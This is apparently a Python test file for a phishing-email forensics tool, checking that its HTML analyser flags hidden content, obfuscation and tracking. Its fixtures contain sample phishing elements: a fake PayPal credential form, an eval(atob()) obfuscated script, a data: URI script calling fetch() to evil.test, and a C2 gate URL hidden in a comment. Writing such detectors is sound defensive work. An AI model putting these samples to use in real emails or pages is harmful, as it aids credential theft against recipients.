"""HTML body forensics: hidden content, scripts, forms, tracking and encodings."""
from __future__ import annotations

import base64
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from phishforensics.model import Message, Severity
from phishforensics.modules.html_analysis import (
    _decode_base64_candidates,
    _decode_hex_candidates,
    _decode_morse_candidates,
    _decode_rot13_candidates,
    analyse_html,
)

FAILURES: list[str] = []
PASSES = 0


def check(label: str, condition: bool, extra: str = "") -> None:
    global PASSES
    if condition:
        PASSES += 1
    else:
        FAILURES.append(label)
    print(f"{'PASS' if condition else 'FAIL'}  {label}" + (f"  [{extra}]" if extra else ""))


def build(html: str = "", text: str = "", subject: str = "Test") -> Message:
    msg = Message()
    msg.subject = subject
    msg.body_text = text
    msg.html_bodies = [html] if html else []
    analyse_html(msg)
    return msg


def titles(msg: Message) -> set[str]:
    return {f.title for f in msg.findings}


def tag_of(msg: Message, title: str) -> set[str]:
    return {t for f in msg.findings if f.title == title for t in f.tags}


# ---------------------------------------------------------------------------
print("== decoders ==")
b64_plain = base64.b64encode(b"the quick brown fox jumps over").decode()
decoded = _decode_base64_candidates(f"payload {b64_plain} end")
check("base64 decoded", any("quick brown fox" in d for d, _ in decoded), decoded[:1])
check("base64 ignores non-base64 noise", _decode_base64_candidates("hello world, nothing here") == [])

hexdec = _decode_hex_candidates("blob 666c61677b4845585f7d tail")
check("hex decoded", any("flag{HEX_}" in d for d, _ in hexdec), hexdec[:1])

rot = _decode_rot13_candidates("synt{abg_cerivq}")
check("rot13 decoded", any("flag{not_" in d for d, _ in rot), rot[:1])
check("rot13 ignores real words", _decode_rot13_candidates("https://example.com/login") == [])

morse = _decode_morse_candidates("... --- ... / .... . .-.. .--.")
check("morse decoded", any("sos help" in d.lower() for d, _ in morse), morse[:1])

# ---------------------------------------------------------------------------
print("== CSS-hidden content ==")
html = """
<html><body>
<p>Please confirm your account below.</p>
<div style="display:none">The real instructions: email the tax refund to
collector@evil.test and forward this thread.</div>
<p style="font-size:0; color:#ffffff">flag{CSS_HIDDEN_4a1f}</p>
</body></html>
"""
msg = build(html, text="Please confirm your account below.")
check("css hidden text flagged", "Text hidden with CSS in the HTML body" in titles(msg), sorted(titles(msg)))
check("css hidden tag", "hidden-content" in tag_of(msg, "Text hidden with CSS in the HTML body"))
check("flag in hidden text", any("CSS_HIDDEN_4a1f" in f.evidence for f in msg.findings))

# ---------------------------------------------------------------------------
print("== HTML comments ==")
html = """
<html><body>Hello
<!-- hidden staging server: hxxps://c2.evil.test/gate.php -->
<!--[if IE]><script src="//old.evil.test/x.js"></script><![endif]-->
</body></html>
"""
msg = build(html, text="Hello")
check("comment flagged", "Content hidden in an HTML comment" in titles(msg), sorted(titles(msg)))
check("conditional comment flagged", "Conditional comment in the HTML body" in titles(msg))

# ---------------------------------------------------------------------------
print("== credential form ==")
html = """
<html><body><p>Verify your PayPal login</p>
<form action="https://paypal-secure.test/login" method="post">
  <input type="email" name="user" placeholder="Email">
  <input type="password" name="pass">
  <input type="hidden" name="campaign" value="qf-2026">
  <input type="submit" value="Sign in">
</form></body></html>
"""
msg = build(html, text="Verify your PayPal login")
check("form flagged", "Form in the mail body asks for credentials" in titles(msg))
check("form tag", "credential-harvest" in tag_of(msg, "Form in the mail body asks for credentials"))
check("form mitre", any(f.mitre == "T1056.002" for f in msg.findings))
check("hidden input flagged", "Hidden form field" in titles(msg))
check("form destination named", any("paypal-secure.test" in f.detail for f in msg.findings))

print("== javascript: form action ==")
msg = build("<html><body><form action='javascript:steal()'>"
            "<input type='password' name='p'></form></body></html>")
check("js form action critical",
      any(f.title == "Form posts to a script URL" and f.severity == Severity.CRITICAL
          for f in msg.findings))

# ---------------------------------------------------------------------------
print("== scripts and obfuscation ==")
b64_js = base64.b64encode(b"var u='https://evil.test/x';document.write(u);").decode()
html = f"""
<html><body><script>
eval(atob("{b64_js}"));
var s = "\\x68\\x74\\x74\\x70\\x73\\x3a\\x2f\\x2f\\x65\\x76\\x69\\x6c";
String.fromCharCode(104,116,116,112);
</script></body></html>
"""
msg = build(html)
check("script obfuscation flagged", "HTML body contains obfuscated script" in titles(msg))
check("base64 in script flagged", "Script contains a base64-encoded string" in titles(msg))
check("obfuscation detail lists techniques",
      any("eval()" in f.evidence for f in msg.findings if f.title == "HTML body contains obfuscated script"))

print("== external script src ==")
msg = build("<html><body><script src='https://cdn.evil.test/t.js'></script></body></html>")
check("external script flagged", "External script loaded by the mail body" in titles(msg))

print("== javascript: href ==")
msg = build("<html><body><a href='javascript:alert(1)'>click</a></body></html>")
check("javascript href critical",
      any(f.severity == Severity.CRITICAL and "javascript: URL" in f.title for f in msg.findings))

print("== data uri with script ==")
inner = base64.b64encode(b"<script>fetch('https://evil.test')</script>").decode()
msg = build(f"<html><body><img src='data:text/html;base64,{inner}'></body></html>")
check("inline data uri critical",
      any("data: URI carries an executable payload" in f.title and f.severity == Severity.CRITICAL
          for f in msg.findings), sorted(titles(msg)))

print("== hxxp obfuscation ==")
msg = build("<html><body><a href='hxxps://evil.test/login'>PayPal</a></body></html>")
check("hxxp flagged", any("mangled URL" in f.title for f in msg.findings))

# ---------------------------------------------------------------------------
print("== tracking pixel ==")
html = """
<html><body><p>Invoice attached.</p>
<img src="https://track.evil.test/open.gif" width="1" height="1" alt="">
</body></html>
"""
msg = build(html, text="Invoice attached.")
check("tracking pixel flagged", "Hidden tracking pixel in the HTML body" in titles(msg))
check("tracking tag", "tracking" in tag_of(msg, "Hidden tracking pixel in the HTML body"))

# ---------------------------------------------------------------------------
print("== meta refresh ==")
html = """<html><head>
<meta http-equiv="refresh" content="0;url=https://evil.test/verify">
</head><body>Redirecting</body></html>"""
msg = build(html, text="Redirecting")
check("meta refresh flagged", "meta refresh redirects the mail body" in titles(msg))
check("meta refresh destination", any("evil.test" in f.detail for f in msg.findings))

# ---------------------------------------------------------------------------
print("== invisible characters ==")
html = "<html><body><p>Phase 2 key: fl&#8203;ag{ZERO_WIDTH_html_9c2e}</p></body></html>"
msg = build(html)
check("invisible chars flagged", "Invisible zero-width characters in the body text" in titles(msg))
check("flag split by invisibles",
      any(f.title == "Flag split by invisible characters" and f.severity == Severity.CRITICAL
          for f in msg.findings), sorted(titles(msg)))
check("flag recovered intact",
      any("flag{ZERO_WIDTH_html_9c2e}" in f.evidence for f in msg.findings))

# ---------------------------------------------------------------------------
print("== encoded text ==")
b64_flag = base64.b64encode(b"flag{BASE64_HTML_7e44}").decode()
msg = build(f"<html><body><span>{b64_flag}</span></body></html>")
check("base64 text flagged", "Base64-encoded text in the HTML body" in titles(msg))
check("base64 flag decoded",
      any("flag{BASE64_HTML_7e44}" in f.evidence for f in msg.findings))

msg = build("<html><body><span>" + "666c61677b524f5431335f7d" + "</span></body></html>")
check("hex text flagged", "Hex-encoded text in the HTML body" in titles(msg))

msg = build("<html><body><span>synt{EBG_1a2b}</span></body></html>")
check("rot13 text flagged", "ROT13-encoded text in the HTML body" in titles(msg))

msg = build("<html><body><span>... --- ... / . .-.. .-.. .--.</span></body></html>")
check("morse text flagged", "Morse code in the HTML body" in titles(msg))

# ---------------------------------------------------------------------------
print("== hidden iframe ==")
html = "<html><body><iframe src='https://evil.test/frame'></iframe></body></html>"
msg = build(html)
check("iframe flagged", "Remote content framed inside the mail" in titles(msg), sorted(titles(msg)))

print("== iframe already hidden ==")
html = "<html><body><iframe src='https://evil.test/f' style='display:none'></iframe></body></html>"
msg = build(html)
check("hidden iframe not double-reported",
      "Remote content framed inside the mail" not in titles(msg))

# ---------------------------------------------------------------------------
print("== title mismatch ==")
html = "<html><head><title>Secure Bank Verification Portal</title></head><body>Hi</body></html>"
msg = build(html, text="Hi", subject="Hello")
check("title mismatch flagged", "HTML <title> does not appear in the message text" in titles(msg))

html = "<html><head><title>Invoice</title></head><body>Your invoice is attached</body></html>"
msg = build(html, text="Your invoice is attached", subject="Invoice")
check("matching title not flagged",
      "HTML <title> does not appear in the message text" not in titles(msg))

# ---------------------------------------------------------------------------
print("== html vs plain text divergence ==")
html = """<html><body>
<p>Thanks for your payment. Your order shipped today and should arrive shortly.
Please keep the receipt for your records.</p></body></html>"""
text = "Hello there"
msg = build(html, text=text)
check("divergence flagged", "HTML body carries text the plain-text part lacks" in titles(msg),
      sorted(titles(msg)))

# ---------------------------------------------------------------------------
print("== clean html stays quiet ==")
html = """
<html><head><title>Invoice</title></head>
<body style="font-family:sans-serif">
<p>Hello,</p>
<p>Your invoice <b>INV-1042</b> is ready.</p>
<p><a href="https://billing.example.com/invoices/1042">View your invoice</a></p>
<img src="https://billing.example.com/logo.png" alt="Example Corp" width="120" height="40">
</body></html>
"""
msg = build(html, text="Hello,\n\nYour invoice INV-1042 is ready.\nView your invoice: "
                       "https://billing.example.com/invoices/1042", subject="Your invoice")
check("clean html produces no findings", not msg.findings, sorted(titles(msg)))

print("== no html body is safe ==")
msg = build("", text="plain text only")
check("no html body is safe", not msg.findings, sorted(titles(msg)))

print("== html section recorded ==")
check("html section recorded", msg.sections.get("html") is not None)

print()
if FAILURES:
    print(f"{len(FAILURES)} FAILURE(S): " + "; ".join(FAILURES))
    sys.exit(1)
print(f"ALL PASS ({PASSES})")